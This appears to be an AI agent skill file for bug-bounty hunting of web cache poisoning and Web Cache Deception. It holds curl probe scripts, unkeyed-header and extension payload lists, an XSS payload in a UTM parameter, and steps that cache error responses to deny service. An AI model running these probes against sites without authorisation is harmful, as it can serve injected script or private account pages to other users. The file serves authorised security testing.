---
name: hunt-cache-poison
description: Hunting skill for cache poison vulnerabilities. Built from 10 public bug bounty reports including X-Forwarded-Host poisoning, X-HTTP-Method-Override / GCS cache, reflected→stored XSS via cache, classic Omer-Gil Web Cache Deception, Cloudflare Cache Deception Armor bypass, session-token cache deception, Akamai hop-by-hop smuggling → server-side edge poisoning, and Kettle's 2024 path-normalization WCD against Cloudflare/Fastly/GCP. Host/X-Forwarded-Host injection that reaches app logic (reset-link poisoning, routing SSRF, OAuth issuer) is owned by hunt-host-header; this skill owns the case where the poisoned response is CACHED and served to other users. Use when hunting cache poisoning, Web Cache Deception, CDN-fronted apps.
sources: github, hackerone_public, portswigger_research, omergil_research, youstin_research
report_count: 8
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "X-Cache: HIT/MISS, CF-Cache-Status, Age: <nonzero>, Via: varnish/cloudfront/fastly"
  - "cdn.*, assets.*, static.*, updates.*, downloads.* subdomains"
  - "Cache-Control: public, max-age=... on responses"
  - "URL paths with static extensions (.css, .js, .jpg) on dynamic routes"
  - "Affiliate/link shortener endpoints: /link/, /go/, /ref/"
requires:
  - "target served through a caching layer (CDN, reverse proxy, or edge cache)"
skip_if:
  - "no caching headers present on any response (all MISS/no-store)"
related_skills:
  hunt-xss: "cache poisoning turns reflected XSS into stored XSS across every CDN-edge visitor"
  hunt-http-smuggling: "smuggling bypasses WAF header stripping to poison cache directly"
  hunt-auth-bypass: "Web Cache Deception leaks authenticated pages to unauth attackers"
  hunt-host-header: "Host/X-Forwarded-Host injection that is NOT cached belongs there"
  triage-validation: "poisoned response MUST be reproducible from separate IP/incognito"

## CONTEXT

- One poisoned cache entry can affect thousands/millions of victims simultaneously
- Two distinct attacks: Cache Poisoning (inject payload into cached response) and Web Cache Deception (trick cache into storing victim's private response)
- CDN misconfiguration caching based on URL path only is root cause #1
- Error responses (404/500) cached without exclusion = easy DoS
- Shared caching of multi-tenant responses = cross-tenant poisoning
- Always use a unique cache-busting query param (?cb=$RANDOM) for probes to avoid prematurely poisoning real keys
- Client-sent Cache-Control: no-cache is generally IGNORED by CDNs on cacheable assets

## GRAPH

### 1. MAP_CACHE_INFRA
type: detect
action: "Identify caching layer and cache key components"
run: |
  # Send GET, inspect cache headers
  curl -sI "https://$TARGET/" | grep -iE "cache-control|cf-cache-status|x-cache|age|via|surrogate|vary|x-served-by"
  # Send twice — if Age increments, response is cached
  curl -sI "https://$TARGET/?cb=$RANDOM" | grep -iE "x-cache|age"
  sleep 2
  curl -sI "https://$TARGET/?cb=$RANDOM" | grep -iE "x-cache|age"
pass: "caching layer identified (HIT/nonzero Age/Via header)" → 2. TEST_UNKEYED_HEADERS
fail: "no caching signals" → 10. NOT_VULNERABLE
note: "Identify: Cloudflare (CF-Cache-Status), Fastly (X-Served-By: cache-), Varnish (Via: varnish), CloudFront (Via: cloudfront)"

### 2. TEST_UNKEYED_HEADERS
type: probe
action: "Test if unkeyed headers are reflected in response body"
run: |
  # Use cache-busting param so probe lands on cache MISS under throwaway key
  CB="cb=probe$RANDOM"
  curl -s "https://$TARGET/?$CB" -H "X-Forwarded-Host: canary-$RANDOM.example" | grep -i "canary"
  # Try multiple headers
  for H in X-Forwarded-Host X-Host X-Forwarded-Server X-HTTP-Host-Override Forwarded X-Original-URL X-Rewrite-URL; do
    RESULT=$(curl -s "https://$TARGET/?$CB" -H "$H: canary-$RANDOM.example" | grep -ic "canary")
    [ "$RESULT" -gt 0 ] && echo "REFLECTED: $H"
  done
  # Also test Origin header → ACAO cache poisoning
  curl -s -I "https://$TARGET/?$CB" -H "Origin: https://evil.example" | grep -i access-control
pass: "header value reflected in response body or ACAO header" → 3. VERIFY_CACHE_POISON
fail: "no reflection" → 5. WEB_CACHE_DECEPTION
note: "Param Miner (Burp) → 'Guess headers' is faster for discovering unkeyed headers"

### 3. VERIFY_CACHE_POISON
type: probe
action: "Poison a cache key and confirm a clean request returns the poisoned response"
run: |
  # Poison with unique key
  POISON_KEY="poison$RANDOM"
  curl -s "https://$TARGET/?cb=$POISON_KEY" -H "X-Forwarded-Host: evilcdn.example" >/dev/null
  # Clean victim view — same URL, NO injected header
  sleep 2
  curl -s "https://$TARGET/?cb=$POISON_KEY" | grep -i "evilcdn.example"
  # Verify from second IP/incognito for blast radius
pass: "clean request returns poisoned response (attacker value in body)" → 4. MEASURE_BLAST_RADIUS
fail: "clean request returns normal response (Vary-keyed or not cached)" → 5. WEB_CACHE_DECEPTION
note: "Reflected ≠ cached. Cached-for-you ≠ cached-for-others. MUST verify from separate IP"

### 4. MEASURE_BLAST_RADIUS
type: detect
action: "Determine cache scope and TTL for severity assessment"
run: |
  curl -sI "https://$TARGET/" | grep -iE "cache-control|age|x-served-by"
  # Global CDN edge = worldwide impact (Critical)
  # Regional/per-PoP = limited impact (High)
  # Single-server = local impact (Medium)
→ 9. WRITE_FINDING

### 5. WEB_CACHE_DECEPTION
type: probe
action: "Append static extensions to dynamic endpoints to trick cache into storing auth content"
run: |
  # Authenticated request with fake static extension
  curl -s -b "session=$SESSION_COOKIE" "https://$TARGET/account/profile.css" -o /tmp/wcd_authed
  # Then fetch same URL WITHOUT auth from different client
  curl -s "https://$TARGET/account/profile.css" -o /tmp/wcd_unauthed
  # Compare — if unauthed gets authed content → WCD confirmed
  diff /tmp/wcd_authed /tmp/wcd_unauthed
  # Try multiple extensions
  for EXT in .css .js .jpg .ico .avif .woff2; do
    curl -s -b "session=$SESSION_COOKIE" "https://$TARGET/account/settings${EXT}" -w "[%{http_code} %{size_download}]\n" -o /dev/null
  done
pass: "unauthenticated request returns authenticated user data" → 9. WRITE_FINDING
fail: "server returns 404 or proper non-cached response" → 6. DOS_POISON
note: "Cloudflare Cache Deception Armor was bypassed with .avif (H1 #1391635) — try obscure extensions"

### 6. DOS_POISON
type: probe
action: "Test if error responses triggered by malformed headers get cached"
run: |
  # Malformed Host → cached error
  curl -s -I "https://$TARGET/js/app.js" -H "X-Forwarded-Host: aaaaaaaa.invalid"
  # Check if next clean request returns error
  curl -sI "https://$TARGET/js/app.js" | grep "HTTP/"
  # Method override → empty body cached
  curl -sI "https://$TARGET/js/app.js" -H "X-HTTP-Method-Override: HEAD"
pass: "clean request returns cached error response" → 9. WRITE_FINDING
fail: "error not cached" → 7. PARAM_POISON

### 7. PARAM_POISON
type: probe
action: "Test unkeyed query parameter poisoning (UTM params reflected and cached)"
run: |
  CB="cb=param$RANDOM"
  curl -s "https://$TARGET/?$CB&utm_source=%22%3E%3Cscript%3Ealert(1)%3C/script%3E" | grep -i "script"
  # Check if clean request to same cb returns poisoned version
  curl -s "https://$TARGET/?$CB" | grep -i "script"
pass: "reflected param cached for clean requests" → 9. WRITE_FINDING
fail: "not reflected or not cached" → 8. ORIGIN_ACAO_POISON

### 8. ORIGIN_ACAO_POISON
type: probe
action: "Test if Origin header is reflected into ACAO and cached"
run: |
  CB="cb=acao$RANDOM"
  curl -sI "https://$TARGET/?$CB" -H "Origin: https://evil.example" | grep -i access-control
  sleep 2
  curl -sI "https://$TARGET/?$CB" | grep -i access-control
pass: "attacker/wildcard ACAO cached → breaks CORS for legit users or enables cross-origin reads" → 9. WRITE_FINDING
fail: "ACAO not cached or properly varied" → 10. NOT_VULNERABLE

### 9. WRITE_FINDING
type: report
severity: "Critical (ATO via WCD or mass XSS via poison) / High (mass redirect/DoS) / Medium (limited scope)"
title: "Cache Poisoning — {subclass} on {endpoint}"
evidence:
  - "poisoned response returned to clean request from separate IP/incognito"
  - "for WCD: authenticated data visible to unauthenticated fetcher"
  - "cache TTL and blast radius documented"
capture: |
  scripts/capture.sh <id> <method> <url>

### 10. NOT_VULNERABLE
type: report
severity: none
action: "No cache poisoning confirmed. Record cache infrastructure details in brain."

## PAYLOADS

### unkeyed_headers
context: "Headers to test as unkeyed inputs for cache poisoning"
values: |
  X-Forwarded-Host
  X-Host
  X-Forwarded-Server
  X-HTTP-Host-Override
  Forwarded
  X-Original-URL
  X-Rewrite-URL
  X-Forwarded-Scheme
  X-Forwarded-Proto
  True-Client-IP
  X-HTTP-Method-Override

### wcd_extensions
context: "Static extensions to append to dynamic routes for Web Cache Deception"
values: |
  .css  .js  .jpg  .ico  .avif  .woff2  .png  .gif  .svg
  ;.css  %2e%2ecss  (path normalization variants per Kettle 2024)

### cache_bust
context: "Always use cache-busting params for probes"
values: |
  ?cb=$RANDOM  (do NOT rely on Cache-Control: no-cache — CDNs ignore it)

## VALIDATION

1. **What can the attacker DO?** Poison a cache entry AND demonstrate a separate unauthenticated request from different client/IP receives the poisoned response. Only your own browser seeing the effect is NOT cache poisoning.

2. **What does the victim LOSE?** Must be: (a) session/account compromise via cached auth content, (b) XSS via poisoned asset, (c) DoS via cached error, or (d) sensitive data disclosed via WCD. "Weird headers" alone is not impact.

3. **Can it be reproduced in 10 minutes?** Send poison → wait for cache store → fetch URL from incognito/different IP → observe poisoned response. Must demo with second client.

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| X-Forwarded-Host poisons cached script src | hunt-xss | Mass stored XSS across all CDN-edge visitors |
| WCD stores authenticated page publicly | hunt-auth-bypass | Attacker reads victim's email/tokens → ATO |
| Smuggled request poisons cache | hunt-http-smuggling | De-sync → poisoned response under victim's URL |
| Cached ACAO: * or attacker origin | hunt-cors | Cross-origin data reads for all users on that edge |
| Cached error DoS on JS asset | DoS | Breaks checkout/storefront for all merchants sharing CDN path |

## REFERENCES

- Shopify X-Forwarded-Host cache poisoning H1 #977851 ($1,300→$6,300): single request, multi-host blast radius
- HackerOne X-Forwarded-Port DoS H1 #409370 ($2,500): cached 301 redirect to invalid port
- GitLab X-HTTP-Method-Override GCS cache DoS H1 #1160407 ($2,500): HEAD body overwrote GET cache entry
- PayPal Web Cache Deception (Omer Gil 2017, $3,000): /myaccount/home/foo.css cached auth page for 5h
- Cloudflare Cache Deception Armor bypass via .avif H1 #1391635: incomplete extension allowlist
- Akamai hop-by-hop smuggling (>$50K total): Connection: Content-Length → desync → global edge poisoning
- Kettle 2024 "Gotta cache 'em all": path-normalization WCD against Cloudflare/Fastly/GCP
- Origin → ACAO cache poisoning H1 #591302: cached permissive ACAO breaks CORS for legit users
